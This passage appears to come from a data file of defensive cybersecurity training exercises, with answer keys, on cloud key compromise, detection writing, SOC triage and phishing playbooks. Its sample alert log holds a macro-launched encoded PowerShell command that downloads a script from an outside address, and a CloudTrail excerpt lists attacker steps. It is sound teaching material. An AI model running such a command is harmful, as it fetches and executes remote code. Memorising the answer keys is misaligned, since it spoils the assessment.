        id: "cloudtrail",
        title: "CloudTrail excerpt for key AKIAEXAMPLEEXAMPLE1 (times in UTC)",
        kind: "log",
        body:
          "eventTime            eventName            sourceIPAddress  userAgent        region     result\n2026-12-18T08:02:11Z GetCallerIdentity    203.0.113.25     aws-cli/2.15     us-east-1  Success\n2026-12-18T08:02:40Z ListBuckets          203.0.113.25     aws-cli/2.15     us-east-1  Success\n2026-12-18T08:03:05Z ListUsers            203.0.113.25     aws-cli/2.15     us-east-1  Success\n2026-12-18T08:03:30Z GetSecretValue       203.0.113.25     aws-cli/2.15     us-east-1  AccessDenied\n2026-12-18T08:05:12Z CreateUser           203.0.113.25     aws-cli/2.15     us-east-1  Success (user: svc-backup2)\n2026-12-18T08:05:48Z AttachUserPolicy     203.0.113.25     aws-cli/2.15     us-east-1  Success (AdministratorAccess)\n2026-12-18T08:06:20Z CreateAccessKey      203.0.113.25     aws-cli/2.15     us-east-1  Success (key for svc-backup2)\n2026-12-18T08:09:02Z StopLogging          203.0.113.25     aws-cli/2.15     us-east-1  Success (trail: org-trail)\n2026-12-18T08:14:47Z RunInstances         203.0.113.25     aws-cli/2.15     ap-southeast-2  Success (8 large instances)",
      },
      {
        id: "owner",
        title: "How the key owner normally works",
        kind: "table",
        body:
          "Item | Normal\nKey | AKIAEXAMPLEEXAMPLE1, long-term key on the IAM user build-bot\nUsed by | The CI server at 198.51.100.40\nUser agent | Build tool, never aws-cli\nRegions | us-east-1 only\nTypical calls | PutObject to the artefact bucket; never creates users",
      },
      {
        id: "plan",
        title: "What the team has today",
        kind: "table",
        body:
          "Item | Today\nLog storage | The trail delivers to a bucket in the same account\nEvidence | Nothing has been copied yet\nResponder access | Two engineers share one administrator login\nPlaybook | None written\nForensics account | None",
      },
    ],
    parts: [
      {
        id: "source",
        kind: "single",
        lesson: 1,
        prompt: "Which log source answers 'what did this access key do in our AWS account?'",
        options: [
          { id: "ct", label: "CloudTrail: every API call is recorded with the key ID, the source address and the time" },
          { id: "az", label: "The Azure Activity log, because it records every cloud action" },
          { id: "ds", label: "Data events only, because management events are not recorded by default" },
          { id: "vpc", label: "VPC flow logs, because they show the user who made each API call" },
        ],
        answer: "ct",
        explanation:
          "Lesson 1: CloudTrail records AWS API calls with the identity, event name, source address and user agent. Management events are on by default, the Azure Activity log is a different provider's record, and flow logs show network traffic, not API callers.",
      },
      {
        id: "timeline",
        kind: "table",
        lesson: 2,
        prompt: "Read the CloudTrail excerpt. Pick the kind of attacker activity each event shows.",
        columns: ["Event", "Activity"],
        rows: [
          { id: "list", label: "ListBuckets and ListUsers", cells: [{ id: "list", column: "Activity" }] },
          { id: "create", label: "CreateUser, AttachUserPolicy and CreateAccessKey", cells: [{ id: "create", column: "Activity" }] },
          { id: "stop", label: "StopLogging on org-trail", cells: [{ id: "stop", column: "Activity" }] },
          { id: "run", label: "RunInstances in ap-southeast-2", cells: [{ id: "run", column: "Activity" }] },
        ],
        options: [
          { id: "discovery", label: "Discovery: learning what the account holds" },
          { id: "persistence", label: "Persistence: keeping access after the first key is gone" },
          { id: "evasion", label: "Hiding: stopping the record of what they did" },
          { id: "mining", label: "Likely cryptocurrency mining in an unused region" },
          { id: "normal", label: "Normal build activity" },
        ],
        answer: { list: "discovery", create: "persistence", stop: "evasion", run: "mining" },
        explanation:
          "Lesson 2: attackers start with discovery calls, then create users and keys for staying power, try to stop logging, and start virtual machines in unused regions, which points to mining. None of it matches the key's normal build activity.",
      },
      {
        id: "scope",
        kind: "multi",
        lesson: 2,
        prompt: "What should the investigation cover beyond the original key's calls? Pick all that apply.",
        options: [
          { id: "newkey", label: "The new user svc-backup2, its administrator policy and its new access key, and anything they then did" },
          { id: "regions", label: "Every region, including ap-southeast-2, not only us-east-1" },
          { id: "denied", label: "The AccessDenied call, because it shows what the attacker tried" },
          { id: "leak", label: "How the key leaked, so the next key does not leak the same way" },
          { id: "onlyone", label: "Only the original key in us-east-1, because that is where it normally works" },
          { id: "ignorefail", label: "Nothing that failed, because failed calls are harmless" },
        ],
        answer: ["newkey", "regions", "denied", "leak"],
        explanation:
          "Lesson 2: look wider than the one key (new users, keys, roles and policies), search every region, treat failed calls as evidence of what was tried, and find the leak route. Looking only at the original key misses the attacker's own new key.",
      },
      {
        id: "unusual",
        kind: "single",
        lesson: 2,
        prompt: "Compare the excerpt with the owner's normal behaviour. What is the strongest sign this was not the build server?",
        options: [
          { id: "ip", label: "The address 203.0.113.25 and the aws-cli user agent are not the CI server's 198.51.100.40 and build tool, and the key never creates users" },
          { id: "time", label: "The calls happened in the morning" },
          { id: "success", label: "Most of the calls succeeded" },
          { id: "format", label: "The key ID starts with AKIA" },
        ],
        answer: "ip",
        explanation:
          "Lesson 2: compare source address and user agent with the owner's normal ones. AKIA only means a long-term key on an IAM user, so it is the same for the real owner and the thief.",
      },
      {
        id: "contain",
        kind: "order",
        lesson: 3,
        prompt: "Put the containment steps in a sensible order.",
        items: [
          { id: "revoke", label: "Revoke active sessions for any role the attacker could have used, and fix the cause so new ones cannot be issued" },
          { id: "record", label: "Record the key's details and last-used information, and preserve the logs" },
          { id: "attacker", label: "Deactivate the attacker's new access key and user, after recording what they hold" },
          { id: "deactivate", label: "Deactivate the leaked key (set it to Inactive, do not delete it)" },
          { id: "rotate", label: "Rotate secrets that the key could read and remove the leak source" },
        ],
        answer: ["record", "deactivate", "attacker", "revoke", "rotate"],
        explanation:
          "Lesson 3: record details first, deactivate rather than delete so the key stays available as evidence, deal with the attacker's own persistence, revoke temporary sessions, then rotate secrets and close the leak route.",
      },
      {
        id: "delete",
        kind: "single",
        lesson: 3,
        prompt: "A teammate wants to delete the leaked key and terminate the eight mining instances straight away. What is the best response?",
        options: [
          { id: "keep", label: "Deactivate the key and snapshot the instances' volumes first, then isolate them with a pre-built isolation group and tell their owners" },
          { id: "delete", label: "Delete both now: a gone key and gone instances cannot be abused" },
          { id: "wait", label: "Do nothing until the insurer replies" },
          { id: "rotate", label: "Rotate the key only; temporary sessions end by themselves at once" },
        ],
        answer: "keep",
        explanation:
          "Lesson 3: deactivate, do not delete, and snapshot before you change anything. Terminating an instance destroys the disk and memory, and rotating a key does not end temporary credentials that were already issued.",
      },
      {
        id: "evidence",
        kind: "multi",
        lesson: 4,
        prompt: "The team wants the evidence to stand up for the insurer. Pick every step that fits.",
        options: [
          { id: "forensics", label: "Share snapshots (and their encryption key) with a separate forensics account and work on copies" },
          { id: "lock", label: "Copy the logs to write-once storage, such as an S3 bucket with Object Lock in compliance mode" },
          { id: "hash", label: "Record a SHA-256 hash of each export and run CloudTrail log file integrity validation" },
          { id: "custody", label: "Keep a custody table: item, source, who collected it, time in UTC, hash, storage and every transfer" },
          { id: "original", label: "Analyse the original volume in the compromised account, since it is the real evidence" },
          { id: "local", label: "Record times in each engineer's local time" },
        ],
        answer: ["forensics", "lock", "hash", "custody"],
        explanation:
          "Lesson 4: preserve first and analyse a copy, move evidence out of the account the attacker controls, hash everything, keep a chain of custody and use UTC. Analysing the original changes timestamps, and local times with no zone cannot be lined up.",
      },
      {
        id: "readiness",
        kind: "multi",
        lesson: 5,
        prompt: "What should Dana set up in advance so the next incident is faster? Pick all that apply.",
        options: [
          { id: "roles", label: "A read-only investigator role and a separate responder role, both needing MFA, with every use logged" },
          { id: "archive", label: "Logs from every account sent to a log archive account that ordinary administrators cannot change" },
          { id: "playbook", label: "A short leaked-access-key playbook, tried in a test account, plus a tabletop exercise" },
          { id: "breakglass", label: "A break-glass account whose credentials are stored offline, and a forensics account with an isolation security group ready" },
          { id: "admin", label: "Full administrator rights for all responders, just in case" },
          { id: "shared", label: "Keep the shared administrator login, because it is quicker" },
        ],
        answer: ["roles", "archive", "playbook", "breakglass"],
        explanation:
          "Lesson 5: set up separate investigator and responder roles with MFA, central protected logging, a practised playbook, a break-glass account and a ready forensics account. Shared or over-broad administrator access removes control and accountability.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "writing-detections",
    slug: "write-a-brute-force-detection",
    ticket: {
      id: "REQ-4032",
      title: "Write a Brute-Force Detection",
      priority: "Normal",
      from: "Ben Alvarez, Security Team Lead",
      request:
        "We need an alert for repeated failed logons followed by a success, and one for password spraying in our cloud sign-ins. Write the logic, test it on the sample data, tune the threshold and document it.",
      requirements: [
        "Use the evidence on this page: Ben's note, the week of baseline counts, the test results and the sign-in sample.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Ben's note",
        kind: "email",
        body:
          "Subject: Password guessing alert\n\nHi,\nManagement wants an alert for password guessing against our Windows servers. We forward Security events 4625 and 4624 to Splunk, and cloud sign-ins to Sentinel. I do not want an alert for every mistyped password, our analysts will stop reading them. The scanner at 198.51.100.50 fails logons on purpose every night. Please write the rule, test it on a week of history and a lab test, tune it and write it up.\nBen",
      },
      {
        id: "baseline",
        title: "A week of failed logons per source (busiest 5-minute window)",
        kind: "table",
        body:
          "Source            Peak failures in 5 min   Note\n198.51.100.50     180                      Approved vulnerability scanner, runs 01:00 to 01:30\n192.0.2.31          4                      Help desk laptop, expired saved password\n192.0.2.57          3                      Finance workstation\nAll other sources   2 or fewer",
      },
      {
        id: "results",
        title: "Test results for the draft rule (10 or more failures then a success, per source, 5 minutes)",
        kind: "log",
        body:
          "7-day history replay: 3 alerts. All 3 from 198.51.100.50 (the scanner).\nLab test (test account, authorised): 12 failed logons then 1 success from 192.0.2.200. The rule fired within 4 minutes.\nLab test 2: 1 failure per account against 40 different accounts from 192.0.2.201. No alert.",
      },
      {
        id: "signins",
        title: "Cloud sign-in sample (Entra ID, one hour)",
        kind: "log",
        body:
          "IPAddress      DistinctUsers  Attempts  ResultType\n203.0.113.9    26             28        50126 (x24), 50034 (x4)\n192.0.2.31      1              3        50126\n198.51.100.80   2              2        50126\n\nLater, same hour: 203.0.113.9 ResultType 0 (success) for user maria.santos@example.com",
      },
    ],
    parts: [
      {
        id: "idea",
        kind: "single",
        lesson: 1,
        prompt: "Which is the best starting statement for Ben's detection?",
        options: [
          { id: "a", label: "Alert on every 4625 event" },
          { id: "b", label: "Alert when one source address fails repeatedly and then succeeds within a short window, so analysts can check whether a guess worked" },
          { id: "c", label: "Alert when 192.0.2.31 fails a logon" },
          { id: "d", label: "Write the query first and decide what it means once it returns rows" },
        ],
        answer: "b",
        explanation:
          "Lesson 1: a good detection describes one behaviour, is actionable, tested and documented. Alerting on every failure fires all day on mistyped passwords and causes alert fatigue, and a single IP address is an indicator an attacker can change.",
      },
      {
        id: "grouping",
        kind: "table",
        lesson: 2,
        prompt: "Pick the logic that fits each situation.",
        columns: ["Situation", "Logic"],
        rows: [
          { id: "brute", label: "Many guesses against one account", cells: [{ id: "brute", column: "Logic" }] },
          { id: "spray", label: "One or two passwords tried against many accounts", cells: [{ id: "spray", column: "Logic" }] },
          { id: "seq", label: "Repeated failures and then a success from the same source", cells: [{ id: "seq", column: "Logic" }] },
          { id: "scan", label: "The approved scanner at 198.51.100.50 fails logons every night", cells: [{ id: "scan", column: "Logic" }] },
        ],
        options: [
          { id: "byuser", label: "Count failures per user" },
          { id: "distinct", label: "Count distinct accounts failed per source address" },
          { id: "sequence", label: "A sequence rule: failures, then a success, grouped by source" },
          { id: "allow", label: "A documented allow-list entry for that one host" },
          { id: "disable", label: "Switch the rule off between 01:00 and 02:00 for everyone" },
        ],
        answer: { brute: "byuser", spray: "distinct", seq: "sequence", scan: "allow" },
        explanation:
          "Lesson 2: grouping decides what is counted together. A spray keeps each per-user count low, so only the count of accounts per source shows it. A failure then a success is more serious than failures alone. Known noise goes on an allow list with a documented reason, kept to the host that caused it.",
      },
      {
        id: "threshold",
        kind: "single",
        lesson: 2,
        prompt: "Using the baseline for the sources other than the scanner, which threshold for failures in 5 minutes is the best starting point?",
        options: [
          { id: "a", label: "3, because the lowest normal peak is 3" },
          { id: "b", label: "10, clearly above the normal peak of 4" },
          { id: "c", label: "100, a round number nobody will reach" },
          { id: "d", label: "1, so nothing is missed" },
        ],
        answer: "b",
        explanation:
          "Lesson 2: choose the window and threshold from real data, clearly above normal. A threshold of 3 or 1 would fire on the help desk laptop and the finance workstation, and a round number picked without looking at the data, such as 100, could miss a real attack.",
      },
      {
        id: "sigma",
        kind: "single",
        lesson: 3,
        prompt: "Which Sigma design counts failed logons per source address over 5 minutes?",
        options: [
          { id: "a", label: "A base rule that matches EventID 4625 (named failed_logon), plus a correlation rule of type event_count that refers to it, groups by IpAddress, has timespan 5m and condition gte 10" },
          { id: "b", label: "A single rule matching EventID 4625 with condition: selection, which fires once per failed logon" },
          { id: "c", label: "A correlation rule that groups by TargetUserName, because the attack is against accounts" },
          { id: "d", label: "A rule with an empty falsepositives list, because the rule has been tested" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: counting over time is done with a correlation rule that refers to a base rule and sets a group-by field, a timespan and a count condition. Check that your converter and backend support correlation. Every rule has some false positives, so falsepositives should name the scanner and expired saved passwords.",
      },
      {
        id: "kql",
        kind: "single",
        lesson: 6,
        prompt: "Which KQL finds password spraying in the cloud sign-in logs?",
        options: [
          { id: "a", label: "SigninLogs | where TimeGenerated > ago(1h) | where ResultType in (\"50126\", \"50034\") | summarize DistinctUsers = dcount(UserPrincipalName), Attempts = count() by IPAddress | where DistinctUsers >= 10" },
          { id: "b", label: "SigninLogs | summarize count() by UserPrincipalName | where count_ >= 10" },
          { id: "c", label: "SigninLogs | where ResultType == \"0\" | take 10" },
          { id: "d", label: "SigninLogs | where IPAddress == \"203.0.113.9\"" },
        ],
        answer: "a",
        explanation:
          "Lesson 6: a spray stays under any per-user threshold by design, so count the distinct accounts that fail from one source in a window, and filter on the invalid-password and unknown-user result codes. A search on one address is an indicator, not a detection, and the query should have a time window rather than reading everything.",
      },
      {
        id: "sample",
        kind: "multi",
        lesson: 6,
        prompt: "What does the cloud sign-in sample show? Choose all that apply.",
        options: [
          { id: "spray", label: "203.0.113.9 failed against 26 different accounts, which fits a spray rather than guessing at one account" },
          { id: "success", label: "The later success for maria.santos from the same address means an account may now be compromised, so this is the high-priority alert" },
          { id: "single", label: "192.0.2.31 with 3 attempts against one account does not look like a spray" },
          { id: "short", label: "A slow spray over days would slip under a one-hour rule, so a second rule over 24 hours with a lower threshold is worth adding" },
          { id: "fine", label: "All failures are normal, so nothing needs doing until the account is locked" },
        ],
        answer: ["spray", "success", "single", "short"],
        explanation:
          "Lesson 6: count distinct accounts per source, treat a success after spraying as the real alarm, and add a longer-window rule for slow sprays. An account that is not locked can still have had its password guessed.",
      },
      {
        id: "response",
        kind: "multi",
        lesson: 6,
        prompt: "The rule fires with a success for maria.santos. Which responses are right? Choose all that apply.",
        options: [
          { id: "confirm", label: "Confirm with the user whether the sign-in was theirs" },
          { id: "revoke", label: "Revoke their sessions and reset the password if it was not them" },
          { id: "check", label: "Check their recent activity and mailbox rules, and make sure multifactor authentication is required" },
          { id: "country", label: "Allow-list the whole country of the source address to stop the alert returning" },
          { id: "ignore", label: "Close the alert because only one account succeeded" },
        ],
        answer: ["confirm", "revoke", "check"],
        explanation:
          "Lesson 6: confirm with the user, revoke sessions, reset the password, check recent activity and mailbox rules and require multifactor authentication. Allow-listing a whole country or provider range hides real attacks. The best long-term defences are multifactor authentication, blocking legacy authentication and smart lockout; the rule tells you when someone is trying.",
      },
      {
        id: "tuning",
        kind: "single",
        lesson: 5,
        prompt: "The history replay produced 3 alerts, all from the scanner, and lab test 2 (a spray) did not fire the logon rule. What is the right tuning?",
        options: [
          { id: "a", label: "Raise the threshold to 500 until the scanner stops alerting" },
          { id: "b", label: "Allow-list the whole 198.51.100.0/24 network" },
          { id: "c", label: "Allow-list only 198.51.100.50 with a recorded reason and review date, and add the distinct-accounts-per-source rule for spraying, changing one thing at a time" },
          { id: "d", label: "Switch the rule off, because it has a false positive" },
        ],
        answer: "c",
        explanation:
          "Lesson 5: tuning adjusts thresholds, windows and allow lists using what testing shows, one change at a time with a recorded reason. Raising the threshold until alerts stop may stop real detection, and an allow-list entry for a whole subnet hides more than the one host that caused the noise. The failed spray test shows a gap that a second rule closes.",
      },
      {
        id: "process",
        kind: "order",
        lesson: 5,
        prompt: "Put the work in order, from idea to a rule the team can rely on.",
        items: [
          { id: "doc", label: "Document the rule (purpose, ATT&CK technique, logic, threshold, false positives, owner, response steps) and keep it in version control" },
          { id: "idea", label: "Write the idea in one sentence and list the log source, event IDs and fields needed" },
          { id: "test", label: "Replay a week of history and run an authorised lab test, then tune one change at a time" },
          { id: "draft", label: "Draft the logic and threshold from a week of real counts, then write the Sigma or SPL/KQL version and check the field names" },
        ],
        answer: ["idea", "draft", "test", "doc"],
        explanation:
          "Lessons 1 to 5: start from the behaviour and check the data exists, choose the threshold from real counts, test it fires on the bad behaviour and stays quiet on normal behaviour (generating failed logons only on systems you are authorised to test), then document it and keep it in version control, as detection as code.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "alert-triage-and-the-soc-workflow",
    slug: "triage-a-queue-of-alerts",
    ticket: {
      id: "INC-4035",
      title: "Triage a Queue of Alerts",
      priority: "High",
      from: "Tom Reyes, SOC Manager, Northwind Dental Group (queue auto-generated at shift start)",
      request:
        "Twelve alerts are waiting at shift start. Six were closed by the automatic duplicate rule overnight. Triage the six that are left: close what is benign, escalate what is not, and make sure each ticket says why.",
      requirements: [
        "Use the evidence on this page: the queue, the enrichment for alert ALR-7701, the alert from LT-0231 and the shift notes.",
        "Complete all ten parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "queue",
        title: "Alert queue at shift start (times in UTC)",
        kind: "table",
        body:
          "ID       Rule                                  Asset / user            Facts\nALR-7701 Failed logons followed by success     FS-02 (finance file server), jlee   41 x event 4625 from 203.0.113.58 between 02:11 and 02:14, then event 4624 (logon type 3) at 02:14\nALR-7702 Port scan detected                    Source 10.20.5.15 (VS-03)  Sweeps 10.20.0.0/16 from 01:00 to 02:40\nALR-7703 Spike in failed logons on FS-02       FS-02                   41 x event 4625 from 203.0.113.58, 02:11 to 02:14 (same events as ALR-7701)\nALR-7704 Office application started PowerShell LT-0231, a.khan         WINWORD.EXE started powershell.exe with an encoded command at 03:02; the command downloads from 203.0.113.99\nALR-7705 Sign-in from a new country            s.patel                 Sign-in at 06:40 from a country never seen for this user, MFA satisfied, device registered\nALR-7706 Possible DNS tunnelling               WS-0145                 About 300 queries to long hash-like subdomains of lookup.avvendor.example, 04:00 to 04:30",
      },
      {
        id: "enrich",
        title: "Enrichment for ALR-7701",
        kind: "note",
        body:
          "Host FS-02     File server, owner Finance IT, criticality high, EDR installed\nUser jlee      Accounts payable, normal hours 08:00-17:00, no admin rights, no leave or travel booked\nAddress        203.0.113.58: not in company ranges, no match in the threat intelligence feed (a new address has no history)\nHistory        No earlier alerts for jlee in 90 days\nChange record  None found for FS-02 tonight\nLog time zone  The firewall exports in US Central time (UTC-6 in December). It shows the first failure at 20:11 on 18 December.",
      },
      {
        id: "notes",
        title: "Shift notes and records",
        kind: "note",
        body:
          "Change record CHG-1182: authorised vulnerability scan from VS-03 (10.20.5.15), 01:00 to 03:00 UTC, all internal ranges. Approved by the IT change board.\nHR travel record: s.patel is on approved business travel to the country in ALR-7705 from 17 to 21 December.\nTuning ticket TUN-88: lookup.avvendor.example is the endpoint protection vendor's cloud lookup service. Its long subdomains are normal. The rule has produced this alert on most workstations every night this month. The detection engineer is Priya Shah.\nRunbook (suspicious activity): Tier 1 triages and writes the ticket. Isolating a host or resetting a password is requested from Tier 2 or the on-call responder and recorded in the ticket. Escalate by phone as well as by ticket when a critical asset or likely compromise is involved.\nOn call tonight: Tier 2 responder Mei Ling Zhou.",
      },
      {
        id: "alert7704",
        title: "ALR-7704 details",
        kind: "log",
        body:
          "03:02:11 UTC  LT-0231  user a.khan\nParent process:  WINWORD.EXE  (opened Invoice-3318.docm from an email attachment at 03:01)\nChild process:   powershell.exe -NoProfile -EncodedCommand JABjAD0A...\nDecoded:         downloads a file from http://203.0.113.99/u.ps1\nNetwork:         connection from LT-0231 to 203.0.113.99:80 at 03:02:13, allowed\nEDR:             sensor healthy; no isolation applied; no other alerts on this host\nUser:            a.khan, sales; laptop is a normal user device; business hours 08:00-17:00",
      },
    ],
    parts: [
      {
        id: "dispositions",
        kind: "table",
        lesson: 2,
        prompt: "Decide each alert in the queue. Use the evidence and the questions from lesson 2.",
        columns: ["Alert", "Decision"],
        rows: [
          { id: "a7701", label: "ALR-7701: failed logons then success on FS-02", cells: [{ id: "a7701", column: "Decision" }] },
          { id: "a7702", label: "ALR-7702: port scan from VS-03", cells: [{ id: "a7702", column: "Decision" }] },
          { id: "a7703", label: "ALR-7703: spike in failed logons on FS-02", cells: [{ id: "a7703", column: "Decision" }] },
          { id: "a7704", label: "ALR-7704: Word started PowerShell on LT-0231", cells: [{ id: "a7704", column: "Decision" }] },
          { id: "a7705", label: "ALR-7705: s.patel signs in from a new country", cells: [{ id: "a7705", column: "Decision" }] },
          { id: "a7706", label: "ALR-7706: DNS tunnelling on WS-0145", cells: [{ id: "a7706", column: "Decision" }] },
        ],
        options: [
          { id: "escalate", label: "Escalate to Tier 2" },
          { id: "btp", label: "Close as benign true positive" },
          { id: "fp", label: "Close as false positive" },
          { id: "dup", label: "Close as duplicate and link it to the main ticket" },
          { id: "wait", label: "Leave it open and see whether it fires again" },
          { id: "reset", label: "Reset the user's password and close it" },
        ],
        answer: { a7701: "escalate", a7702: "btp", a7703: "dup", a7704: "escalate", a7705: "btp", a7706: "fp" },
        explanation:
          "Lesson 2: the rule worked in ALR-7702 and ALR-7705, but the activity is real and authorised (change record CHG-1182, the HR travel record), so they are benign true positives. ALR-7703 repeats the same events as ALR-7701, so it is a duplicate. The long vendor subdomains in ALR-7706 are normal (tuning ticket TUN-88), so it is a false positive. ALR-7701 and ALR-7704 meet the escalation criteria of lesson 4.",
      },
      {
        id: "worksteps",
        kind: "order",
        lesson: 2,
        prompt: "Put the steps for working ALR-7701 in order.",
        items: [
          { id: "request", label: "Escalate with the ticket and a phone call to the on-call responder" },
          { id: "read", label: "Read the raw evidence: the log entries, user, source, destination and time" },
          { id: "decide", label: "Decide, using the facts and the asset's importance" },
          { id: "enrich", label: "Enrich: asset, user, address, history and change records" },
          { id: "write", label: "Write the escalation note, including what you have and have not done" },
        ],
        answer: ["read", "enrich", "decide", "write", "request"],
        explanation:
          "Lessons 2 to 4: begin with the raw evidence, not the title; enrich only as far as the runbook needs; decide; then write the note so it stands alone and hand it on. A phone call alone, or a ticket alone, can sit unread, so do both for a critical asset.",
      },
      {
        id: "enrichment",
        kind: "multi",
        lesson: 3,
        prompt: "Which enrichment steps are right for ALR-7701? Choose all that apply.",
        options: [
          { id: "asset", label: "Check FS-02 in the CMDB: owner, role and criticality" },
          { id: "user", label: "Check jlee's normal hours, role and any leave or travel" },
          { id: "addr", label: "Check 203.0.113.58 against company ranges, threat intelligence and a WHOIS or ASN lookup" },
          { id: "history", label: "Look for earlier alerts and tickets for jlee and FS-02, and for a change record" },
          { id: "paste", label: "Paste the internal hostname and username into a public website to see what it says" },
          { id: "clean", label: "Treat the clean reputation of 203.0.113.58 as proof the logon was safe" },
        ],
        answer: ["asset", "user", "addr", "history"],
        explanation:
          "Lesson 3: asset, identity, network, history and change records are the context that turns an alert into a decision. A public lookup service may keep what you submit, so do not paste internal names into one, and a clean reputation proves nothing because new infrastructure has no history.",
      },
      {
        id: "timezone",
        kind: "single",
        lesson: 3,
        prompt: "The firewall export shows the first failure at 20:11 on 18 December in US Central time (UTC-6). How do you write it in the ticket?",
        options: [
          { id: "a", label: "20:11, with no time zone, because the SOC knows the firewall is in Central" },
          { id: "b", label: "02:11 UTC on 19 December, noting that the source log is in US Central time" },
          { id: "c", label: "14:11 UTC on 18 December, because UTC is behind local time" },
          { id: "d", label: "Whichever time the person reading the ticket will find easiest" },
        ],
        answer: "b",
        explanation:
          "Lesson 3: SOCs usually work in UTC, and mixing local time with UTC is a common cause of wrong conclusions. Central time is six hours behind UTC in December, so 20:11 on the 18th is 02:11 UTC on the 19th, which also matches the Windows events on FS-02.",
      },
      {
        id: "escalatewhen",
        kind: "single",
        lesson: 4,
        prompt: "A colleague says to wait until you can prove jlee's password was guessed before escalating ALR-7701. What is the right answer?",
        options: [
          { id: "a", label: "Wait: escalating without proof wastes Tier 2's time" },
          { id: "b", label: "Escalate now because the alert meets the criteria: a critical asset, a likely compromise and an unexplained external logon" },
          { id: "c", label: "Reset jlee's password yourself first, then escalate" },
          { id: "d", label: "Close it and watch for a second alert" },
        ],
        answer: "b",
        explanation:
          "Lesson 4: escalate when the alert meets the criteria, not only when you feel certain, because waiting for proof can cost hours in a live attack. Resetting the password is containment that the runbook says you request from Tier 2 and record.",
      },
      {
        id: "role",
        kind: "single",
        lesson: 1,
        prompt: "ALR-7704 looks like a real attack on LT-0231. What does a Tier 1 analyst do about isolating the laptop?",
        options: [
          { id: "a", label: "Isolate it at once without telling anyone, to stop the spread" },
          { id: "b", label: "Ask Tier 2 or the on-call responder to isolate it, in the ticket and by phone, and note that no containment has been taken yet" },
          { id: "c", label: "Leave it alone: monitoring analysts never ask for containment" },
          { id: "d", label: "Delete the document from the user's mailbox and close the ticket" },
        ],
        answer: "b",
        explanation:
          "Lesson 1 and the runbook: Tier 1 usually recommends or requests containment, and isolating a host often needs approval. Lesson 4: record what you did and did not do, and never take containment you are not authorised to take.",
      },
      {
        id: "note",
        kind: "multi",
        lesson: 6,
        prompt: "Which belong in the escalation note for ALR-7704? Choose all that apply.",
        options: [
          { id: "conclusion", label: "The conclusion first: probable malicious macro, confidence, and what you need from Tier 2" },
          { id: "evidence", label: "The evidence: alert ID, user, host, UTC times, the parent and child processes and the address contacted" },
          { id: "ruledout", label: "What you checked and ruled out, including checks that found nothing, such as no other alerts on the host" },
          { id: "notdone", label: "What has not been done: the user has not been contacted and the host is not isolated" },
          { id: "body", label: "The full text of the user's email and the attachment contents" },
          { id: "vague", label: "A one-line request to \"please investigate\"" },
        ],
        answer: ["conclusion", "evidence", "ruledout", "notdone"],
        explanation:
          "Lesson 6: conclusion first, then evidence with UTC times, then what you checked and ruled out, then what has and has not been done. Keep personal data and message bodies out of a ticket many people can read, and never send a note with no evidence, because the receiver starts from zero.",
      },
      {
        id: "closenote",
        kind: "single",
        lesson: 4,
        prompt: "Which closing note should go on ALR-7702?",
        options: [
          { id: "a", label: "Closed: looks fine." },
          { id: "b", label: "Closed as benign true positive. Scan came from VS-03 (10.20.5.15) between 01:00 and 02:40 UTC and matches change record CHG-1182 (01:00 to 03:00 UTC). No action needed." },
          { id: "c", label: "Closed as false positive. The rule is wrong, please delete it." },
          { id: "d", label: "Closed. Same as yesterday." },
        ],
        answer: "b",
        explanation:
          "Lessons 2 and 4: a close note gives the disposition and the reason, with the source, the time and the change record, so someone can check it later. \"Same as yesterday\" is the mistake of closing on history, and the rule worked as written, so it is not a false positive.",
      },
      {
        id: "tuning",
        kind: "single",
        lesson: 5,
        prompt: "ALR-7706 has fired on most workstations every night this month and is always closed. What should you do?",
        options: [
          { id: "a", label: "Keep closing it each night; it is only noise" },
          { id: "b", label: "Close it as a false positive and tell the detection engineer, Priya Shah, with the rule name and examples so the rule can be tuned" },
          { id: "c", label: "Switch the rule off yourself" },
          { id: "d", label: "Escalate it to Tier 2 every night to be safe" },
        ],
        answer: "b",
        explanation:
          "Lesson 5: do not simply close the same false positive again and again. Send the rule name and examples to the detection engineer so it can be tuned without losing real detections. Alert fatigue is how real attacks slip through.",
      },
      {
        id: "metrics",
        kind: "multi",
        lesson: 7,
        prompt: "Tom wants to reward the analyst who closes the most alerts per shift and show mean time to respond on the dashboard. Which statements are true? Choose all that apply.",
        options: [
          { id: "goodhart", label: "When closing speed becomes a target, analysts learn to close quickly, not to investigate well (Goodhart's law)" },
          { id: "sample", label: "Pair speed measures with a quality check, such as a supervisor reviewing a sample of closed tickets" },
          { id: "median", label: "A mean can hide one incident that took days, so also report the median and a high percentile" },
          { id: "volume", label: "A high alert volume always means a high workload" },
          { id: "nomiss", label: "A very low false positive rate proves the detections are working" },
        ],
        answer: ["goodhart", "sample", "median"],
        explanation:
          "Lesson 7: a measure that becomes a target stops being a good measure, averages hide the tail, and speed needs a quality counter-measure. Volume is not workload (count analyst time), and a rule tuned so tightly that it never fires has an excellent false positive rate and no value.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "security-automation-and-soar",
    slug: "design-a-phishing-playbook",
    ticket: {
      id: "REQ-4037",
      title: "Design a Phishing Playbook",
      priority: "Normal",
      from: "Tom Reyes, SOC Manager",
      request:
        "Analysts handle the same reported phishing steps by hand each time. Draft a playbook that automates enrichment and requires approval before blocking.",
      requirements: [
        "Use the evidence on this page: Tom's note, the current manual steps and the volume figures.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Tom's note",
        kind: "email",
        body:
          "Subject: Phishing reports are eating the day\n\nHi,\nStaff forward suspicious emails to the phishing mailbox and an analyst works each one by hand. It is the same routine every time and two analysts do it differently. I want a SOAR playbook, but I do not want a machine deleting mail or blocking a partner on a weak signal. Show me which steps are automatic and where a person decides, and how we will know it helped.\nTom",
      },
      {
        id: "manual",
        title: "Today's manual steps",
        kind: "table",
        body:
          "Step | What the analyst does\nA | Opens the email and copies out the sender, URLs and attachments\nB | Looks up each URL, domain and file hash on a reputation service\nC | Searches other mailboxes for the same message\nD | Decides whether it is malicious\nE | Removes the message from mailboxes and blocks the sender\nF | Replies to the person who reported it and closes the ticket",
      },
      {
        id: "volume",
        title: "Volume and timing",
        kind: "table",
        body:
